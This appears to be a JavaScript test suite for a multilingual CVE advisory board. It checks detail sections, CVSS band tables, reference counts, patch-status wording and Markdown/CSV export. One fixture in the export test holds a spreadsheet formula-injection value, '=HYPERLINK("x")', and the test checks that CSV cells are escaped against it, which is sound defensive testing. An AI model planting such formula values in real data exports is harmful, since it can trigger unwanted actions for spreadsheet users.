    cve_facts: { 'CVE-1': { vectors: [V31, { ...V31, version: '4.0' }], cwes: [{ cweId: 'CWE-1', description: 'x' }] } },
    distro_rows: [{ label: 'U', package: 'p', state: 'fixed', version: '1', later: { notice: 'USN-1-1', version: '1.1' } }],
    kev_fields: { 'CVE-1': { ransomware: 'Unknown', due: '2026-11-30' }, 'CVE-2': { ransomware: 'Known', due: '2026-12-01' } },
    mentions: [{ kind: 'writeup', url: 'https://a.com' }], nuclei_templates: { 'CVE-1': ['https://h/CVE-1.yaml'] } };
  const epss = { score_date: '2026-12-02', cves: { 'CVE-1': { epss: '0.5', percentile: '0.9' } } };
  const heads = (said) => said.map((x) => (typeof x === 'string' ? x.replace(/^CVE-\d(, CVE-\d)*: /, '').slice(0, 6) : x.dl ? 'list' : x.table ? 'table' : x.lead.slice(0, 6)));
  // 11 made: the other version leaves
  assert.deepEqual(heads(detailSentences(doc, 'ko', epss)), ['list', 'table', '묶인 2건은', '수정 버전은', '배포판별 p', '2026-1', 'CISA K', 'CISA K', 'CISA가 ', 'CISA가 ']);
  assert.equal(DETAILS_MAX, 10);
  const sizes = (groups) => groups.map((g) => `${g.label} ${g.units.length}`);
  assert.deepEqual(sizes(detailGroups(doc, 'ko', epss)), ['공격 특성 1', '취약점 유형 1', 'CVSS 점수 분포 1', '수정 현황 2', '악용 위험 5']);
  // under the cap nothing leaves, in the section's order; an empty group is left out
  const few = { ...doc, kev_fields: {}, cve_facts: {} };
  assert.deepEqual(heads(detailSentences(few, 'en')), ['The 2 ', 'Fixed ', 'Distri']);
  assert.deepEqual(sizes(detailGroups(few, 'ja')), ['CVSS スコア分布 1', '修正状況 2']);
  assert.deepEqual(detailGroups({ cves: ['CVE-1'], patch_status: 'fixed' }, 'ko'), [{ key: 'fix', label: '수정 현황', units: ['수정 버전이 나와 있습니다.'], starts: [] }]);
});

// A group with five or more scored CVEs gets, under the range, its CVEs by FIRST's CVSS bands, labelled by the
// numbers only, each with its count and its share of all the group's CVEs (text and a bar); 0.0 is a band of its own,
// never 점수 대기; 0.0 and 점수 대기 only when they hold any.
test('a group of five or more scored CVEs counts them by CVSS band under the range', () => {
  const group = (s) => { const cves = s.map((_, k) => `CVE-${k + 1}`); return { cves, top_cve: 'CVE-1', cvss: 9.8, cve_scores: Object.fromEntries(cves.map((c, k) => [c, { cvss: s[k] }])) }; };
  const [range, { table }] = detailSentences(group([9.8, 9.0, 8.95, 6.9, 0.1, 0, null]), 'ko');
  assert.match(range, /^묶인 7건 중 점수가 확인된 6건은 CVSS 0\.0~9\.8/);
  assert.deepEqual([table.cls, table.caption, table.cols], ['bands', 'CVSS 점수 구간별 CVE 7건', ['점수 구간', 'CVE 수', '비율']]);
  const shown = (rows) => rows.map(([label, n, [pct, bar]]) => `${label} ${n} ${pct.kids[0]} ${bar.share}`);
  assert.deepEqual(shown(table.rows), ['9.0~10.0 3 42.9% 42.9', '7.0~8.9 0 0.0% 0', '4.0~6.9 1 14.3% 14.3', '0.1~3.9 1 14.3% 14.3', '0.0 1 14.3% 14.3', '점수 대기 1 14.3% 14.3']);
  assert.deepEqual(shown(detailSentences(group([9.8, 8, 7, 5, 2]), 'en')[1].table.rows), ['9.0–10.0 1 20.0% 20', '7.0–8.9 2 40.0% 40', '4.0–6.9 1 20.0% 20', '0.1–3.9 1 20.0% 20']);
  assert.deepEqual(detailSentences(group([9.8, 8, 7, 5, 2]), 'ja')[1].table.caption, 'CVSS スコア帯別の CVE 5件');
  assert.equal(detailSentences(group([9.8, 8, 7, 5, null]), 'ko').length, 1); // four scored: the range alone
});

// 참고 자료 counts the links it lists, in the fixed order (official notice, national CERT notice, analyses, discussions,
// repositories); under 대처법 the one official notice's link or a jump with the same count; the CVE block lists every
// CVE of a group once, with its line where it has one.
test('the foot counts the links it lists, the official notice under 대처법 by the same count, and one CVE block', () => {
  const m = (kind, url) => ({ kind, url });
  const group = { cves: ['CVE-2026-1001', 'CVE-2026-1002', 'CVE-2026-1003'], cve_texts: { 'CVE-2026-1002': 'A flaw.' },
    cve_links: { 'CVE-2026-1002': [m('advisory', 'https://v.com/2')] },
    mentions: [m('writeup', 'https://w.com'), m('notice', 'https://boho.kr/1'), m('advisory', 'https://v.com/2'), m('advisory', 'https://v.com/all'), m('discussion', 'https://d.com')] };
  // the advisory a CVE row links is in the block, not counted in 참고 자료
  assert.equal(refsHead(group, 'ko'), '참고 자료 · 보안 공지 1건 · 보호나라 공지 1건 · 분석 글 1건 · 토론 1건');
  assert.deepEqual(mentionGroups(listedMentions(group, 'ko')).map((g) => g.kind), ['advisory', 'notice', 'writeup', 'discussion']);
  assert.deepEqual(officialNotice(group, 'ko'), { url: 'https://v.com/all' });
  const two = { ...group, mentions: [...group.mentions, m('advisory', 'https://v.com/b')] };
  assert.deepEqual(officialNotice(two, 'ko'), { n: 2 });
  assert.match(refsHead(two, 'ko'), /보안 공지 2건/);
  assert.equal(WORDS.ko.officialMany(2), '공식 보안 공지 2건 보기');
  assert.equal(officialNotice({ ...group, mentions: [m('writeup', 'https://w.com')] }, 'ko'), null);
  assert.deepEqual(cveRows(group, 'ko'), [{ cve: 'CVE-2026-1001', text: '' }, { cve: 'CVE-2026-1002', text: 'A flaw.' }, { cve: 'CVE-2026-1003', text: '' }]);
  assert.deepEqual(cveRows({ cves: ['CVE-2026-1001', 'CVE-2026-1002'], cve_texts: {} }, 'ko'), []); // two, no line: the facts name them
  assert.deepEqual(cveRows({ cves: ['CVE-2026-1001'], cve_texts: { 'CVE-2026-1001': 'x' } }, 'ko'), []);
});

// Under a group's 해당 조건, when every entry names its CVEs and they are not all of the group's, one line says only
// those are listed; an entry with no ids holds for the whole group: no line.
test("a group's conditions that name some of its CVEs say so in one quiet line", () => {
  const i = { cves: ['CVE-2026-1001', 'CVE-2026-1002', 'CVE-2026-1003'] };
  assert.equal(conditionsNote(i, ['CVE-2026-1001: the renderer is compromised', 'CVE-2026-1001, CVE-2026-1002: OLE is on'], 'ko'), '조건이 확인된 CVE만 적었습니다 (3건 중 2건)');
  assert.equal(conditionsNote(i, ['CVE-2026-1002: x'], 'en'), 'Only the CVEs with a known condition are listed (1 of 3)');
  assert.equal(conditionsNote(i, ['CVE-2026-1002: x'], 'ja'), '条件が確認された CVE のみ記載しています（3件中1件）');
  assert.equal(conditionsNote(i, ['CVE-2026-1001: x', 'Windows: version 11'], 'ko'), ''); // an entry for the whole group
  assert.equal(conditionsNote(i, ['CVE-2026-1001, CVE-2026-1002, CVE-2026-1003: x'], 'ko'), ''); // all of them
  assert.equal(conditionsNote({ cves: ['CVE-2026-1001'] }, ['CVE-2026-1001: x'], 'ko'), ''); // one CVE
});

// Past twelve CVEs the box holds the first twelve's conditions alone and each other CVE's own line says its own.
test("past twelve CVEs the box points to the CVEs' own lines, and a line not there yet is said to be awaited", () => {
  const cves = Array.from({ length: 13 }, (_, n) => `CVE-2026-${1000 + n}`);
  const i = { cves, lines_pending: true, cve_texts: Object.fromEntries(cves.slice(0, 12).map((cve) => [cve, 'A flaw.'])), summary: { ko: { cve_lines: [{ cve: cves[0], text: 'x' }] } } };
  assert.equal(conditionsNote(i, [`${cves[0]}: x`], 'ko'), '나머지 CVE 조건은 하단에서 확인하세요');
  assert.equal(conditionsNote(i, [`${cves[0]}: x`, 'Windows: version 11'], 'ko'), '나머지 CVE 조건은 하단에서 확인하세요');
  assert.equal(conditionsNote(i, [], 'ko'), ''); // no box, no line under it
  assert.equal(conditionsNote({ cves: cves.slice(1) }, [`${cves[1]}: x`], 'ko'), '조건이 확인된 CVE만 적었습니다 (12건 중 1건)');
  assert.equal(WORDS.ko.conditionPending, '조건 대기중입니다');
  assert.deepEqual(cves.filter((cve) => conditionPending(i, cve, 'ko')), cves.slice(1, 12)); // the last has no description: nothing is asked of it
  assert.equal(conditionPending({ ...i, cves: cves.slice(1) }, cves[1], 'ko'), false); // twelve: the box holds them
  assert.equal(conditionPending({ ...i, lines_pending: undefined }, cves[1], 'ko'), false); // the pipeline asks no more
});

// The brief: over every page document the site holds (web/data/pages; none in a fresh checkout), in the three
// languages, the section composes whole: no empty group or list, no empty or broken part, no doubled punctuation, ten
// units at most, no unit said twice on a page, no full-width bracket in Japanese. Prints nothing on success.
test('every page document composes its 세부 정보 whole in every language', () => {
  const dir = new URL('../web/data/pages/', import.meta.url);
  if (!existsSync(dir)) return;
  const BAD = /undefined|null|NaN|\[object|\(\)|（）|(?!::)[.,;:!?。、]{2}/; // "::" is a name's (Perl FindBin::libs), not glue
  for (const f of readdirSync(dir).filter((x) => x.endsWith('.json'))) {
    const i = JSON.parse(readFileSync(new URL(f, dir), 'utf8'));
    const epssFile = new URL(`../epss/${f}`, dir);
    const epss = existsSync(epssFile) ? JSON.parse(readFileSync(epssFile, 'utf8')) : null;
    for (const lang of LANGS) {
      const groups = detailGroups(i, lang, epss);
      assert.ok(groups.every((g) => g.label && g.units.length), `${f} ${lang}: an empty group`);
      const said = detailSentences(i, lang, epss);
      assert.ok(said.length <= DETAILS_MAX, `${f} ${lang}: ${said.length} units`);
      const texts = said.map((x) => (typeof x === 'string' ? x : JSON.stringify(x)));
      assert.equal(new Set(texts).size, texts.length, `${f} ${lang}: a unit twice`);
      // a table's type cell may be empty (a record with no text for its id)
      const parts = (u) => (u.dl ? [u.dl.head, ...u.dl.rows.flat()] : u.table ? [u.table.caption, ...u.table.cols, ...u.table.rows.flatMap((r) => r.slice(1))]
        : [u.lead, ...u.groups.flatMap((g) => [g.name, g.state, ...g.rows.flatMap((r) => [r.label, r.state])])]);
      for (const x of said.flatMap((u) => (typeof u === 'string' ? [u] : parts(u)))) {
        assert.ok(x && !BAD.test(x), `${f} ${lang}: ${x}`);
        assert.ok(lang !== 'ja' || !/[（）]/.test(x), `${f} ja: ${x}`);
      }
      assert.ok(said.every((u) => typeof u === 'string' || u.dl || u.table || (u.groups.length && u.groups.every((g) => g.rows.length))), `${f} ${lang}: an empty group`);
    }
  }
});

// The Summarizer's patch status in words, for the four values the Pipeline writes besides "unknown"; "unknown" and
// any other value draw nothing (no word guessed for vendor_side, which it never writes).
test("the patch status is a word for fixed, partial, unpatched and eol only", () => {
  assert.deepEqual(['fixed', 'partial', 'unpatched', 'eol'].map((s) => patchWord({ patch_status: s }, 'ko')), ['수정 버전 있음', '일부만 수정', '수정 버전 아직 없음', '수정 안 함']);
  assert.deepEqual(['fixed', 'partial', 'unpatched', 'eol'].map((s) => patchWord({ patch_status: s }, 'en')), ['Fix available', 'Partly fixed', 'No fix yet', "Won't be fixed"]);
  assert.deepEqual(['fixed', 'partial', 'unpatched', 'eol'].map((s) => patchWord({ patch_status: s }, 'ja')), ['修正バージョンあり', '一部のみ修正', '修正バージョン未提供', 'サポート終了']);
  for (const patch_status of ['unknown', 'vendor_side', undefined, null, 'toString', 3]) assert.equal(patchWord({ patch_status }, 'en'), '');
});

// The list shown, copied as a Markdown table or a CSV (listTable): what the Board lists, in its order.
import { listTable } from '../web/board.mjs';
test('the list copies as a Markdown table or a CSV: one line per Incident, a fold\'s members at its place', () => {
  const attacked = { id: 'CVE-2026-1', cves: ['CVE-2026-1', 'CVE-2026-2'], cvss: 9.8, kev: true, mentions: [],
    published: '2026-11-30T12:00:00Z', first_seen: '2026-11-30T12:05:00Z', products: [{ id: 'acme:foo', name: 'Foo' }],
    summary: { products: ['Foo'], en: { title: 'Foo | Bar, "quoted"\r\nsecond line' }, ko: { title: '푸 문제' } } };
  const bare = { id: 'https://example.com/post', cves: [], cvss: null, mentions: [], first_seen: '2026-11-29T12:00:00Z',
    brief: { text: '=HYPERLINK("x")' }, products: [{ id: 'fastify:@fastify/middie', name: '@fastify/middie' }] };
  const member = (n) => ({ id: `CVE-2026-1${n}`, cves: [`CVE-2026-1${n}`], cvss: 5, mentions: [], first_seen: '2026-11-28T12:00:00Z',
    products: [{ id: 'ibm:x', name: `Tool ${n}` }], quick_title: { en: { title: `Tool ${n} flaw` } } });
  const items = [attacked, { fold: 'ibm|2026-11-28', vendor: 'ibm', incidents: [member(2), member(1)] }, bare];
  const link = (i) => `https://b/#i=${encodeURIComponent(i.id)}`;
  const md = listTable(items, 'md', 'en', link).split('\n');
  assert.deepEqual(md, [
    '| Risk | Title | CVE | CVSS | Products | Published | Link |',
    '| --- | --- | --- | --- | --- | --- | --- |',
    '| Urgent · Attacked | Foo \\| Bar, "quoted" second line | CVE-2026-1 CVE-2026-2 | 9.8 | Foo | 2026-11-30 | https://b/#i=CVE-2026-1 |',
    '| Notice | Tool 2 flaw | CVE-2026-12 | 5.0 | IBM Tool 2 | 2026-11-28 | https://b/#i=CVE-2026-12 |',
    '| Notice | Tool 1 flaw | CVE-2026-11 | 5.0 | IBM Tool 1 | 2026-11-28 | https://b/#i=CVE-2026-11 |',
    '| Notice | =HYPERLINK("x") |  |  | @fastify/middie | 2026-11-29 | https://b/#i=https%3A%2F%2Fexample.com%2Fpost |',
  ]);
  const csv = listTable(items, 'csv', 'en', link).split('\r\n');
  assert.equal(csv.length, 5);
  assert.equal(csv[0], 'Risk,Title,CVE,CVSS,Products,Published,Link');
  // RFC 4180 quoting; a cell a spreadsheet would run as a formula (=, +, -, @) starts with an apostrophe
  assert.equal(csv[1], 'Urgent · Attacked,"Foo | Bar, ""quoted"" second line",CVE-2026-1 CVE-2026-2,9.8,Foo,2026-11-30,https://b/#i=CVE-2026-1');
  assert.equal(csv[4], `Notice,"'=HYPERLINK(""x"")",,,'@fastify/middie,2026-11-29,https://b/#i=https%3A%2F%2Fexample.com%2Fpost`);
  assert.equal(listTable(items, 'md', 'ko', link).split('\n')[2].split(' | ').slice(0, 2).join(' | '), '| 긴급 · 공격 발생 | 푸 문제');
  assert.equal(listTable([], 'csv', 'ja', link), '危険度,タイトル,CVE,CVSS,製品,公開日,リンク');
  // a source that wrote a day alone: the day as written, as the row draws it (dateCell), not the instant's day
  const dayAlone = { ...member(3), published_day: '2026-11-25', published: '2026-11-27T12:00:00Z' };
  assert.equal(listTable([dayAlone], 'csv', 'en', link).split('\r\n')[1].split(',')[5], '2026-11-25');
});
